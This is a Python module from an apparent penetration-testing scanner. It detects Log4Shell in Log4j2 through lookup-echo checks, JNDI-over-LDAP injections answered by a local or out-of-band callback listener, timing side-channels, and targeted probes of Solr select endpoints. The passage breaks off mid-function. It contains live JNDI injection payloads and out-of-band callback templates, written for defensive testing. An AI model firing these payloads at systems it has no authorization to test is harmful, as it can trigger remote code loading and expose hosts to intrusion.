# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/framework_zero_day_engines.py
"""
框架级 0day / 复杂反序列化引擎组（v104 新增）
Log4ShellEngine / FastjsonDeserializationEngine / Struts2OGNLEngine / Spring4ShellEngine / ViewStateEngine
设计原则：所有判定都基于"字节级指纹在攻击响应中出现、且在基线响应中不出现"，未命中即返回 None，控制误报。
"""
import asyncio
import json
import re
import base64
import secrets
import statistics
import time
from typing import Dict, List, Optional, Tuple

from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import async_get, async_post, build_attack_url
from vulnclaw.engines.base import (
    BaseEngine, enrich_finding, find_signature_outside_payload,
)

# ============================================================
# ============================================================
_OOB_ATTEMPTED: Dict[str, set] = {}  # engine_name -> set(origin)

# 2026-11-30 目标级自探针去重：同一 POST 端点一次扫描只探一次（对齐 _run_oob_scan 的端点粒度）。
_SELF_PROBE_ATTEMPTED: Dict[str, set] = {}  # engine_name -> set(post_url)


def _origin_of(url: str) -> str:
    try:
        from urllib.parse import urlsplit
        host = urlsplit(url).netloc or url
    except Exception:  # noqa: BLE001
        host = url
    return host


def _run_oob_scan_key(engine_name: str, url: str) -> str:
    # Extracted separately, guard tests can assert granularity directly without actually initiating blind request
    _u = str(url or '').split('?', 1)[0].rstrip('/')
    if not _u:
        _u = _origin_of(url)
    return f'{engine_name}:{_u}'

async def _run_oob_scan(
    engine_name: str,
    url: str,
    param: str,
    parsed_query: str,
    session,
    payload_templates: List[str],
    type_label: str,
    evidence_note: str,
    recommendation: str,
    oob_wait: int = 12,
    deadline=None,  # 2026-11-17: orchestrator deadline (gates the 3 probe loops)
) -> Optional[Dict]:
    """统一 OOB 盲打：注入外带载荷 → 轮询回调 → 命中即返回 Critical finding。

    只读探测（DNS/HTTP 回调），绝不写文件；无 OOB 通道或超时都返回 None（不产生误报）。

    防自回调误报：payload 内含 http://<token>.<oob>/ 这类「期望被目标请求」的地址，
    若 async_get 跟随重定向，目标一旦把该地址反射进 Location，扫描器自己就会去请求它，
    自产 DNS/HTTP 回调并被 token 命中，误判为 Critical 实锤。故全程 allow_redirects=False。
    """
    # Deduplication granularity must fall on **endpoints** rather than origin.
    key = _run_oob_scan_key(engine_name, url)
    dedup = _OOB_ATTEMPTED.setdefault(engine_name, set())
    if key in dedup:
        return None
    dedup.add(key)

    from vulnclaw.core.oob_channel import (
        OOBChannel,
        is_oob_blocked,
        local_oob_channel,
        local_oob_ldap_base,
        wait_local_oob,
    )

    # P0 circuit breaker: External ban (zero callbacks reaching the threshold) or channel in circuit breaker → skip the entire segment.
    if is_oob_blocked(_origin_of(url)):
        logger.debug(f"[{engine_name}] OOB 熔断生效，跳过 {url} 的带外盲打")
        return None

    from vulnclaw.config import settings as _st
    _local_base = str(_st.oob_base_url or "").strip().rstrip("/")
    _local_ldap = local_oob_ldap_base()
    if _local_base and _local_ldap:
        token = secrets.token_hex(8)
        ldap_host = _local_ldap.split("://", 1)[-1]   # 127.0.0.1:PORT
        obs_http = f"{_local_base}/{token}"
        obs_tcp = f"{ldap_host}/{token}"              # -> ldap://127.0.0.1:PORT/{token}/a
        sent = 0
        # 2026-12-13 (R14-H OOB budget determinism): mirror the EL three-layer budget
        # (ELInjectionEngine.check). Legacy criterion was bare wall-clock
        # (time.monotonic() >= deadline); its cutoff drifted across rounds with
        # bundle semaphore wait and QPS throttling. New criterion: a deterministic
        # attempt cap (settings.el_max_payload_attempts, shared with EL - no new
        # settings key) gates requests sent; the wall-clock deadline stays only as
        # a fallback quantized to 100ms buckets. The criterion actually used is
        # recorded in the finding's oob_budget_criterion field.
        _fw_attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _fw_deadline_quant = (
            None if deadline is None else (float(deadline) // 0.1 + 1.0) * 0.1
        )
        _fw_budget_criterion = (
            f"attempt_cap[{_fw_attempt_cap}]"
            if _fw_attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for template in payload_templates:
            if _fw_attempt_cap > 0 and sent >= _fw_attempt_cap:
                logger.debug(f"[{engine_name}] OOB budget exhausted deterministically ({sent}/{_fw_attempt_cap} requests sent)")
                return None
            if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                    and time.monotonic() >= _fw_deadline_quant):
                logger.debug(f"[{engine_name}] OOB wall-clock budget exhausted (100ms-quantized)")
                return None
            t_lower = template.lower()
            if "dns:" in t_lower or "getbyname" in t_lower:
                continue
            payload = template.replace("{OBS_HTTP}", obs_http).replace("{OBS_DNS}", obs_tcp)
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True, allow_redirects=False)
            except Exception:  # noqa: BLE001
                pass
            sent += 1
            await asyncio.sleep(0.4)
        if not sent:
            return None
        if not await wait_local_oob(token, timeout=oob_wait):
            return None
        chan = local_oob_channel(token) or "tcp"
        return enrich_finding({
            'url': url,
            'parameter': param,
            'payload': f'OOB 本地回环 {type_label} -> {obs_http}',
            'type': f'{type_label}(本地回环实锤)',
            'severity': 'Critical',
            'engine_confidence': '高',
            'confidence': 'high',
            'evidence': (
                f'{evidence_note}。本地目标注入后本机监听器收到回连（token={token}，'
                f'LDAP/TCP 监听 {ldap_host}），'
                f'复现：curl -s --max-time 5 \'{obs_http}\''
                f' —— 无回显环境本地实锤，可能可 RCE'
            ),
            'oob_evidence': {
                'ts': time.strftime('%Y-%m-%dT%H:%M:%S'),
                'channel': chan,
                'token': token,
                'detail': obs_http if chan == 'http' else f"{_local_ldap}/{token}",
                'reproduce': f"curl -s --max-time 5 '{obs_http}'",
            },
            'oob_budget_criterion': _fw_budget_criterion,
            'recommendation': recommendation,
        })

    ch = OOBChannel()
    try:
        probe = await ch.make_probe("https")
    except Exception:  # noqa: BLE001
        logger.debug(f"[{engine_name}] OOB 通道异常，跳过")
        return None
    if not probe:
        return None

    token = probe["token"]
    obs_http = probe["url"]          # https://<token>.<domain>/
    obs_dns = probe.get("dns") or f"{token}.{probe['domain']}"  # URL-type channels (webhook/selfhost) have no DNS form, make_probe's dns slot has been bottomed out as callback URL, no self-parsing as {token}.{domain} here.
    logger.debug(f"[{engine_name}] OOB 盲打 -> {obs_dns}")

    # 2026-12-13 (R14-H OOB budget determinism): mirror the EL three-layer budget
    # (ELInjectionEngine.check): deterministic attempt cap gates requests sent
    # (this phase owns its own counter because the local-OOB branch above always
    # returns and may have skipped counter init); wall-clock stays only as a
    # 100ms-quantized fallback (cap=0 only). Criterion recorded in the finding's
    # oob_budget_criterion field.
    _fw_attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
    _fw_deadline_quant = (
        None if deadline is None else (float(deadline) // 0.1 + 1.0) * 0.1
    )
    _fw_budget_criterion = (
        f"attempt_cap[{_fw_attempt_cap}]"
        if _fw_attempt_cap > 0 else "deadline_quantized_100ms"
    )
    _sent_main = 0
    for template in payload_templates:
        if _fw_attempt_cap > 0 and _sent_main >= _fw_attempt_cap:
            logger.debug(f"[{engine_name}] OOB budget exhausted deterministically ({_sent_main}/{_fw_attempt_cap} requests sent)")
            return None
        if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                and time.monotonic() >= _fw_deadline_quant):
            logger.debug(f"[{engine_name}] OOB wall-clock budget exhausted (100ms-quantized)")
            return None
        payload = template.replace("{OBS_HTTP}", obs_http).replace("{OBS_DNS}", obs_dns)
        attack_url = build_attack_url(url, param, payload, parsed_query)
        try:
            await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True, allow_redirects=False)
        except Exception:  # noqa: BLE001
            pass
        _sent_main += 1
        await asyncio.sleep(0.4)

    _proto_probes = getattr(ch, "protocol_probes", None)
    if _proto_probes is not None:
        for _proto, _cb in (_proto_probes(token) or {}).items():
            if _fw_attempt_cap > 0 and _sent_main >= _fw_attempt_cap:
                logger.debug(f"[{engine_name}] OOB protocol-probe budget exhausted deterministically ({_sent_main}/{_fw_attempt_cap})")
                return None
            if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                    and time.monotonic() >= _fw_deadline_quant):
                logger.debug(f"[{engine_name}] OOB protocol-probe wall-clock budget exhausted (100ms-quantized)")
                return None
            if _proto in ("dns", "http", "https"):
                continue
            _probe_url = build_attack_url(url, param, _cb, parsed_query)
            try:
                await async_get(_probe_url, session=session, timeout=settings.timeout, no_retry=True, allow_redirects=False)
            except Exception:  # noqa: BLE001
                pass
            _sent_main += 1
            await asyncio.sleep(0.2)

    hits = await ch.wait_for_interaction(token, timeout=oob_wait,
                                         target=_origin_of(url))
    if not hits:
        return None
    first = hits[0]
    proto = first.protocol
    ts = (first.extra or {}).get("timestamp") or first.extra.get("time") or first.time or ""
    repro_curl = f"curl -s --max-time 5 '{obs_dns}'" if "://" in obs_dns else f"curl -s --max-time 5 'http://{obs_dns}/'"
    return enrich_finding({
        'url': url,
        'parameter': param,
        'payload': f'OOB {type_label} -> {obs_dns}',
        'type': f'{type_label}(带外实锤)',
        'severity': 'Critical',
        'engine_confidence': '高',
        'confidence': 'high',
        'evidence': (
            f'{evidence_note}。注入后收到带外回调（{proto}）host={obs_dns}，'
            f'条数={len(hits)}，首条回调节点时间={ts}。'
            f'复现：{repro_curl} —— 无回显环境实锤，可能可 RCE'
        ),
        'oob_evidence': {
            'protocol': proto, 'host': obs_dns, 'token': token,
            'callback_count': len(hits),
            'callback_time': ts,
            'reproduce': repro_curl,
        },
        'oob_budget_criterion': _fw_budget_criterion,
        'recommendation': recommendation,
    })


# ============================================================
# ============================================================
# 2026-11-30 目标级自探针：已知语义端点表（模块级常量，数据驱动）。
# solr Admin 是 Angular SPA —— 爬虫 0 表单 0 URL 参数，check() 里带 L3 实锤
# （宿主 LDAP 诱饵捕获 BER bindRequest）的 POST q 向量永远轮不到对应端点。
# 表内每项: (端点模板, POST 参数名)；{core} 由 /solr/admin/cores 解析或常见名回退填充。
_LOG4SHELL_KNOWN_ENDPOINTS: List[Tuple[str, str]] = [
    ('/solr/{core}/select', 'q'),
]
_LOG4SHELL_CORE_FALLBACKS: Tuple[str, ...] = ('demo', 'collection1', 'gettingstarted')


class Log4ShellEngine(BaseEngine):
    """Log4j2 Lookup 注入检测（基于 ${lookup} 解析值回显判定，非外带回显）

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 基于 ${lookup} 内联解析值回显比对（sys:java.version / java:version / sys:os.name / date:yyyy / env:USER）判定 JNDI Lookup 注入（CVE-2021-44228 系列）。
    - cannot_detect: 无回显（blind）场景且无外带回显通道时无法判定；RCE 深度利用（反弹 shell/文件写入/远程加载 class）不在本引擎范围；${...} 被旋转或净化导致解析无回显时会漏检。
    - 前置条件: 请求参数/请求头能被目标 Log4j2 记录并触发 lookup 解析；解析结果需在实际响应中内联回显。
    """

    name = "log4shell"
    description = "Log4j2 Lookup 注入检测（${lookup} 内联解析值回显）"

    JNDI_TIME_DELTA_S = 2.0
    JNDI_TIME_MIN_S = 2.5

    # Retain the absolute threshold in the old semantics: the included samples must still be >= JNDI_TIME_MIN_S.
    # (Normal loopback request <0.2s, cannot be caused by JNDI external connection delay).
    JNDI_TIME_SAMPLES = 3
    JNDI_TIME_MIN_HITS = 2

    # Critical 'time side-channel confirmation', similar to the historical false confirmation on 11-08.
    # Physical basis: JNDI external connection delay is a **fixed magnitude** (connection timeout/query time), not growing with the site baseline.
    JNDI_TIME_MAX_BASE_S = 3.0
    JNDI_TIME_MAX_BASE_SPREAD_S = 1.5
    JNDI_TIME_MIN_RATIO = 1.5

    priority_params = [
        "id", "name", "q", "user", "x", "jndi", "log", "msg", "message",
        "keyword", "path", "redirect", "callback",
    ]

    payloads: List[Tuple[str, str]] = [
        ("${sys:java.version}", "lookup-sys.java.version"),
        ("${java:version}", "lookup-java"),
        ("${sys:os.name}", "lookup-sys.os.name"),
        ("${date:yyyy}", "lookup-date-year"),
        ("${env:USER}", "lookup-env.USER"),
    ]

    RESOLVERS = [
        (r"(?i)\bjava\s+version\s*[:#]?\s*\d", "${sys:java.version}"),
        (r"(?i)\bjava\s*[:#]?\s*\d", "${java:version}"),
        (r"(?i)\b(?:linux|windows|mac os|darwin|aix|solaris)\b", "${sys:os.name}"),
        (r"\b20\d{2}\b", "${date:yyyy}"),
    ]

    # 目标级自探针预算：每目标最多发 SELF_PROBE_MAX_POSTS 个 POST（超出截断）。
    SELF_PROBE_MAX_POSTS = 8

    async def _probe_known_semantic_endpoints(
        self,
        url: str,
        session,
        parsed_query: str = '',
        deadline=None,
    ) -> Optional[Dict]:
        """已知语义端点定向探测（目标级自探针，opt-in 语义）。

        对齐 vulnspec runner._probe_no_point_self 先例：显式 opt-in（仅本地/私网
        目标且本地 LDAP OOB 通道存在才执行）、预算受控（≤8 POST）、失败静默。
        爬虫发现不到 POST 表单时，依据模块级端点表 _LOG4SHELL_KNOWN_ENDPOINTS
        对 /solr/<core>/select 各发 1 次 POST（q=JNDI payload + 本地 OOB token）；
        wait_local_oob 命中 → 产出与 POST 向量同款实锤 finding（type 标注
        「目标级自探针」）。非本地目标或无 OOB → 立即返回 None（零新增请求）。
        """
        try:
            from urllib.parse import urlsplit
            _sp = urlsplit(url)
            _host = (_sp.hostname or '').lower()
        except Exception:  # noqa: BLE001 - URL 解析失败不探测
            return None
        if not _host:
            return None
        _is_local = (
            _host in ('localhost', 'host.docker.internal')
            or _host.startswith(('127.', '10.', '192.168.'))
            or (
                _host.startswith('172.')
                and _host.split('.', 1)[-1].split('.', 1)[0].isdigit()
                and 16 <= int(_host.split('.', 1)[-1].split('.', 1)[0]) <= 31
            )
        )
        if not _is_local:
            return None
        from vulnclaw.core.oob_channel import (
            wait_local_oob as _wait_local,
            local_oob_channel as _local_chan,
            local_oob_ldap_base as _local_ldap_base,
        )
        _local_ldap = _local_ldap_base()
        if not _local_ldap:
            return None
        _ldaphost = _local_ldap.split('://', 1)[-1]
        from vulnclaw.core.utils import async_get as _aget, async_post as _apost

        _base = (url.split('/solr', 1)[0] if re.search(r'/solr(/|$)', _sp.path or '')
                 else f"{_sp.scheme}://{_sp.netloc}")

        async def _admin_core_names() -> List[str]:
            """core 名优先从 /solr/admin/cores?wt=json 解析（status 对象键）；失败回退常见名。"""
            for _admin in ('/solr/admin/cores?wt=json', '/solr/admin/cores'):
                try:
                    _r = await _aget(_base + _admin, session=session,
                                     timeout=settings.timeout, no_retry=True)
                except Exception:  # noqa: BLE001 - 单次探测失败继续回退
                    continue
                if _r is None:
                    continue
                try:
                    _body = json.loads(_r[1] or '')
                    _status = _body.get('status') or {}
                    if not isinstance(_status, dict):
                        continue
                    _cores = _status.get('status') if isinstance(_status.get('status'), dict) else _status
                    _names = [k for k, v in _cores.items() if isinstance(v, dict)]
                    if _names:
                        return _names
                except Exception:  # noqa: BLE001 - 非 JSON 响应回退常见名
                    continue
            return list(_LOG4SHELL_CORE_FALLBACKS)

        _candidates: List[Tuple[str, str]] = []
        for _tpl, _pparam in _LOG4SHELL_KNOWN_ENDPOINTS:
            if '{core}' in _tpl:
                for _core in await _admin_core_names():
                    _candidates.append((_base + _tpl.replace('{core}', _core), _pparam))
            else:
                _candidates.append((_base + _tpl, _pparam))
        if not _candidates:
            return None
        _dedup = _SELF_PROBE_ATTEMPTED.setdefault(self.name, set())
        _fresh = [(u, p) for (u, p) in _candidates if u not in _dedup]
        if not _fresh:
            return None
        # 2026-12-13 (R14-H deadline determinism): the known-endpoint probe loop
        # gains the shared deterministic attempt cap (el_max_payload_attempts)
        # with a 100ms-quantized wall-clock fallback (cap=0 only).
        _probe_attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _probe_deadline_quant = (
            None if deadline is None else (float(deadline) // 0.1 + 1.0) * 0.1
        )
        _probe_budget_criterion = (
            f"attempt_cap[{_probe_attempt_cap}]"
            if _probe_attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for _probe_i, (_post_url, _pparam) in enumerate(_fresh[:self.SELF_PROBE_MAX_POSTS]):
            _dedup.add(_post_url)
            if _probe_attempt_cap > 0 and _probe_i >= _probe_attempt_cap:
                self.log_debug(
                    f"Log4Shell probe budget exhausted deterministically: "
                    f"{_probe_i}/{_probe_attempt_cap} posts attempted"
                )
                break
            if (_probe_attempt_cap <= 0 and _probe_deadline_quant is not None
                    and time.monotonic() >= _probe_deadline_quant):
                break
            _ptoken = secrets.token_hex(8)
            _pj = '${jndi:ldap://' + _ldaphost + '/' + _ptoken + '}'
            try:
                await _apost(_post_url, data={_pparam: _pj}, session=session,
                             timeout=settings.timeout, no_retry=True)
            except Exception:  # noqa: BLE001 - 单端点故障不阻断其余候选
                continue
            if await _wait_local(_ptoken, timeout=12):
                _chan = _local_chan(_ptoken) or 'ldap'
                return enrich_finding({
                    'url': _post_url,
                    'parameter': _pparam,
                    'payload': _pj,
                    'type': 'Log4j2 JNDI 注入(POST form 目标级自探针·本地回环实锤)',
                    'severity': 'Critical',
                    'log4shell_budget_criterion': _probe_budget_criterion,
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'probe_source': 'target-self-probe',
                    'evidence': (
                        f'目标级自探针：POST 已知语义端点 {_post_url} 注入 JNDI 后本机 '
                        f'LDAP/TCP 监听器收到回连（token={_ptoken}，{_local_ldap}）'
                        f'—— log4j2 真实解析 Lookup 并出站（L3）。该端点此前因爬虫'
                        f'发现不到 POST 表单而轮不到 POST 向量。复现：POST {_post_url} '
                        f'data={_pparam}={_pj}'
                    ),
                    'oob_evidence': {
                        'ts': time.strftime('%Y-%m-%dT%H:%M:%S'),
                        'channel': _chan,
                        'token': _ptoken,
                        'detail': _local_ldap + '/' + _ptoken,
                        'reproduce': f'POST {_post_url} data={_pparam}={_pj}',
                    },
                    'recommendation': '升级 Log4j2 至 2.17.1+，禁用 JNDI Lookup，或设置 log4j2.formatMsgNoLookups=true',
                })
        return None


    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""
        overload_patterns = [re.compile(rx) for rx, _ in self.RESOLVERS]

        # note archived during the English-only comment cleanup; the original Chinese text is kept in the cleanup change log
        _deadline = kwargs.get('deadline')
        try:
            _base_url = build_attack_url(url, param, "1", parsed_query) if param else url
        except Exception:  # noqa: BLE001 - URL construction failure rolls back to the original URL, the timing benchmark can still run.
            _base_url = url
        _base_samples: List[float] = []
        _base_statuses: List[int] = []
        # 2026-12-13 (R14-H deadline determinism): the deterministic attempt cap
        # (el_max_payload_attempts) bounds PAYLOAD loops (payload echo + jndi
        # time-diff vectors); baseline sampling below is a fixed-size measurement
        # leg, not payload attempts. Wall-clock stays as a 100ms-quantized fallback
        # (cap=0 only). The payload loop records log4shell_budget_criterion.
        _fw_attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _fw_deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _fw_budget_criterion = (
            f"attempt_cap[{_fw_attempt_cap}]"
            if _fw_attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for _bi in range(self.JNDI_TIME_SAMPLES):
            if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                    and time.monotonic() >= _fw_deadline_quant):
                break
            try:
                _t0 = time.monotonic()
                _base = await async_get(_base_url, session=session, timeout=settings.timeout, no_retry=True)
                _base_dt = time.monotonic() - _t0
            except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, a single baseline failure only loses one sample.
                continue
            if _base is None:
                continue
            _base_samples.append(_base_dt)
            _base_statuses.append((_base[0] if isinstance(_base, tuple) else getattr(_base, 'status', 0)) or 0)
        # studio FP lesson (2026-12-06): CF challenge transient delay + ATK/BASE status divergence misjudged as Critical.
        # Timing differential gate must verify attack/baseline leg status consistency.
        _base_status = statistics.mode(_base_statuses) if _base_statuses else 0
        _base_median = statistics.median(_base_samples) if _base_samples else 0.0
        _base_spread = (max(_base_samples) - min(_base_samples)) if _base_samples else 0.0
        _jndi_threshold = _base_median + self.JNDI_TIME_DELTA_S
        _timing_discriminative = (
            _base_median <= self.JNDI_TIME_MAX_BASE_S
            and _base_spread < self.JNDI_TIME_MAX_BASE_SPREAD_S
        )

        for _payload_i, (payload, desc) in enumerate(self.payloads):
            # 2026-12-13 (R14-H deadline determinism): deterministic attempt cap is
            # the primary cutoff; bare wall-clock becomes a 100ms-quantized
            # fallback used only when the cap is 0. The criterion actually used is
            # recorded in findings as log4shell_budget_criterion.
            if _fw_attempt_cap > 0 and _payload_i >= _fw_attempt_cap:
                self.log_debug(
                    f"Log4Shell budget exhausted deterministically ({param}): "
                    f"{_payload_i}/{_fw_attempt_cap} payloads attempted"
                )
                break
            if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                    and time.monotonic() >= _fw_deadline_quant):
                self.log_debug(f"Log4Shell wall-clock budget exhausted (100ms-quantized, {param})")
                break
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, a single point of exception must not interrupt the main process.
                self.log_debug(f"Log4Shell 检测异常 {param}: {e}")
                continue

            if not isinstance(text, str) or not text:
                continue
            if payload in text:
                continue

            for (rx, pl), rxo in zip(self.RESOLVERS, overload_patterns):
                if pl != payload:
                    continue
                if rxo.search(text) and not rxo.search(normal_text):
                    _fw_headers = resp[2] if isinstance(resp, tuple) and len(resp) >= 3 else None
                    try:
                        from vulnclaw.core.response_origin import classify_origin as _fw_origin_fn
                        _fw_origin = _fw_origin_fn(status, text, _fw_headers)
                        _fw_edge = _fw_origin.source in ("edge", "generic_error")
                    except ImportError as _wire_err:
                        self.log_debug(f"❌ response_origin 接线错误（不得静默降级）: {_wire_err}")
                        _fw_edge = False
                    except Exception as _run_err:
                        self.log_debug(f"suppressed exception (response_origin 运行时异常，保守放行): {_run_err}")
                        _fw_edge = False
                    _fw_sev, _fw_conf_e = 'Critical', 'high'
                    _fw_ec = '高'
                    _fw_evidence = f'注入 `{payload}` 后响应中该字面量消失且出现解析值（命中 `{rxo.pattern}`），基线无 —— 日志框架解析 Lookup，可能可 JNDI 外带 RCE'
                    _fw_type = f'Log4j2 Lookup注入({desc})'
                    if _fw_edge:
                        _fw_sev, _fw_conf_e = 'Info', 'low'
                        _fw_ec = '低'
                        _fw_type = f'Log4j2 Lookup注入({desc})（边缘页回显，待人工确认）'
                        _fw_evidence += f'（response_origin={_fw_origin.source}：解析值特征来自边缘/错误页正文，不能证明 Lookup 被解析，需人工复核）'
                    finding = {
                        'url': attack_url,
                        'parameter': param,
                        'payload': payload,
                        'type': _fw_type,
                        'severity': _fw_sev,
                        'engine_confidence': _fw_ec,
                        'confidence': _fw_conf_e,
                        'evidence': _fw_evidence,
                        'status_code': status,
                        'log4shell_budget_criterion': _fw_budget_criterion,
                        'recommendation': '升级 Log4j2 至 2.17.1+，禁用 JNDI Lookup，或设置 log4j2.formatMsgNoLookups=true',
                    }
                    return enrich_finding(finding)

        # 2026-11-29 solr:8.11.0 容器实测（L3：LDAP BER bindRequest ×2 捕获）：
        # POST form 的 q 参数是 solr 真实 JNDI 载体——GET q= 会被 Lucene
        # SyntaxError 字面量回显（不进 log4j message，无 Lookup），POST 同参
        # 请求会进入 S.Request INFO 日志消息 => jndi 被求值并外连。
        try:
            from vulnclaw.core.utils import async_post as _apost
            from vulnclaw.core.oob_channel import (
                wait_local_oob as _wait_local,
                local_oob_channel as _local_chan,
                local_oob_ldap_base as _local_ldap_base,
                local_oob_hits_file as _local_hits_file,
            )
            _local_ldap = _local_ldap_base()
            _hits_file = _local_hits_file()
            if _local_ldap and _hits_file:
                _post_url = (build_attack_url(url, param, '1', parsed_query)
                             if param else url)
                _ptoken = secrets.token_hex(8)
                _ldaphost = _local_ldap.split('://', 1)[-1]
                _pj = '${jndi:ldap://' + _ldaphost + '/' + _ptoken + '}'
                _pdata = {param or 'q': _pj}
                try:
                    await _apost(_post_url, data=_pdata, session=session,
                                 timeout=settings.timeout, no_retry=True)
                except Exception:  # noqa: BLE001
                    pass
                if await _wait_local(_ptoken, timeout=12):
                    _chan = _local_chan(_ptoken) or 'ldap'
                    return enrich_finding({
                        'url': _post_url,
                        'parameter': param,
                        'payload': _pj,
                        'type': 'Log4j2 JNDI 注入(POST form 本地回环实锤)',
                        'severity': 'Critical',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': (
                            f'POST form 注入 JNDI 后本机 LDAP/TCP 监听器收到回连'
                            f'（token={_ptoken}，{_local_ldap}）—— log4j2 真实解析 Lookup'
                            f'并出站（L3）。复现：POST {_post_url} data={param}={_pj}'
                        ),
                        'oob_evidence': {
                            'ts': time.strftime('%Y-%m-%dT%H:%M:%S'),
                            'channel': _chan,
                            'token': _ptoken,
                            'detail': _local_ldap + '/' + _ptoken,
                            'reproduce': f'POST {_post_url} data={param}={_pj}',
                        },
                        'recommendation': '升级 Log4j2 至 2.17.1+，禁用 JNDI Lookup，或设置 log4j2.formatMsgNoLookups=true',
                    })
        except Exception as _post_err:  # noqa: BLE001 - POST 线故障不阻断主流程
            self.log_debug(f'Log4Shell POST 向量异常: {_post_err}')
        _jndi_time_payloads = [
            ("${jndi:ldap://127.0.0.1:1389/x}", "jndi-ldap 延时探测"),
            ("${jndi:dns://127.0.0.1/x}", "jndi-dns 延时探测"),
        ]
        # R14-H: the time-diff vectors are payload attempts too - they share the
        # same deterministic cap with the payload echo loop (total budget).
        _fw_payloads_used = (
            min(_fw_attempt_cap, len(self.payloads))
            if _fw_attempt_cap > 0 else len(self.payloads)
        )
        for _jp_i, (_jp, _jd) in enumerate(_jndi_time_payloads):
            if _fw_attempt_cap > 0 and _fw_payloads_used + _jp_i >= _fw_attempt_cap:
                self.log_debug(
                    f"Log4Shell time-diff budget exhausted deterministically "
                    f"({_fw_payloads_used}+{_jp_i}/{_fw_attempt_cap})"
                )
                break
            if len(_base_samples) < self.JNDI_TIME_SAMPLES:
                self.log_debug(
                    f"Log4Shell 时间差分线跳过：基线仅采到 {len(_base_samples)}/"
                    f"{self.JNDI_TIME_SAMPLES} 个样本（样本不足 ⇒ 中位数不可信，不做差分判定）"
                )
                break
            _attack = build_attack_url(url, param, _jp, parsed_query)
            _atk_samples: List[float] = []
            _atk_status_samples: List[int] = []
            _last_status = 0
            for _ai in range(self.JNDI_TIME_SAMPLES):
                if (_fw_attempt_cap <= 0 and _fw_deadline_quant is not None
                        and time.monotonic() >= _fw_deadline_quant):
                    break
                try:
                    _t0 = time.monotonic()
                    _resp = await async_get(_attack, session=session, timeout=settings.timeout, no_retry=True)
                    _dt = time.monotonic() - _t0
                except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions do not interrupt
                    continue
                if _resp is None:
                    continue
                _last_status = (_resp[0] if isinstance(_resp, tuple) else getattr(_resp, 'status', 0)) or 0
                _atk_samples.append(_dt)
                _atk_status_samples.append(_last_status)
            if len(_atk_samples) < self.JNDI_TIME_SAMPLES:
                continue
            _status_diverged = sum(1 for _s in _atk_status_samples if _s != _base_status)
            if _status_diverged >= max(1, len(_atk_status_samples) // 2):
                # Attack leg majority status diverged (WAF 403 challenge) => delay from interception layer, no Critical.
                self.log_debug(
                    f"Log4Shell timing downgraded: status divergence {_status_diverged}/{len(_atk_status_samples)}"
                    f"(attack {_atk_status_samples} vs baseline {_base_status}) => skip Critical verdict"
                )
                continue
            _atk_median = statistics.median(_atk_samples)
            # A 'relative baseline significantly slower' must be required for discriminability.
            _base_floor = max(_base_median, 1e-3)
            _hits = [
                d for d in _atk_samples
                if d > _jndi_threshold
                and d >= self.JNDI_TIME_MIN_S
                and d >= _base_floor * self.JNDI_TIME_MIN_RATIO
            ]
            if len(_hits) < self.JNDI_TIME_MIN_HITS:
                continue
            if not _timing_discriminative:
                _base_txt_i = "、".join(f"{d:.2f}s" for d in _base_samples)
                _atk_txt_i = "、".join(f"{d:.2f}s" for d in _atk_samples)
                return enrich_finding({
                    'url': _attack,
                    'parameter': param,
                    'payload': _jp,
                    'type': f'Log4j2 JNDI 注入({_jd}-时间差分不可判定，待人工/OOB)',
                    'severity': 'Info',
                    'engine_confidence': '低',
                    'confidence': 'low',
                    'needs_manual': True,
                    'evidence': (
                        f'注入 {_jp} 后攻击腿采样 {len(_atk_samples)} 次（{_atk_txt_i}，中位数 {_atk_median:.2f}s），'
                        f'基线腿采样 {len(_base_samples)} 次（{_base_txt_i}，中位数 {_base_median:.2f}s，'
                        f'极差 {_base_spread:.2f}s）；原始差分命中 {len(_hits)}/{len(_atk_samples)} 次，'
                        f'但基线中位数 {_base_median:.2f}s（> {self.JNDI_TIME_MAX_BASE_S:.1f}s 判慢）'
                        f'或本底抖动极差 {_base_spread:.2f}s（≥ {self.JNDI_TIME_MAX_BASE_SPREAD_S:.1f}s 判抖）'
                        f'⇒ 该站点上时间差分无判别力，延时差可完全由本底噪声造成，'
                        f'不声称时间侧信道实锤；需 OOB 回连或人工复核确认'
                    ),
                    'status_code': _last_status,
                    'recommendation': '升级 Log4j2 至 2.17.1+，禁用 JNDI Lookup，或设置 log4j2.formatMsgNoLookups=true',
                })
            _base_txt = "、".join(f"{d:.2f}s" for d in _base_samples)
            _atk_txt = "、".join(f"{d:.2f}s" for d in _atk_samples)
            return enrich_finding({
                'url': _attack,
                'parameter': param,
                'payload': _jp,
                'type': f'Log4j2 JNDI 注入({_jd}-时间差分)',
                'severity': 'Critical',
                'engine_confidence': '高',
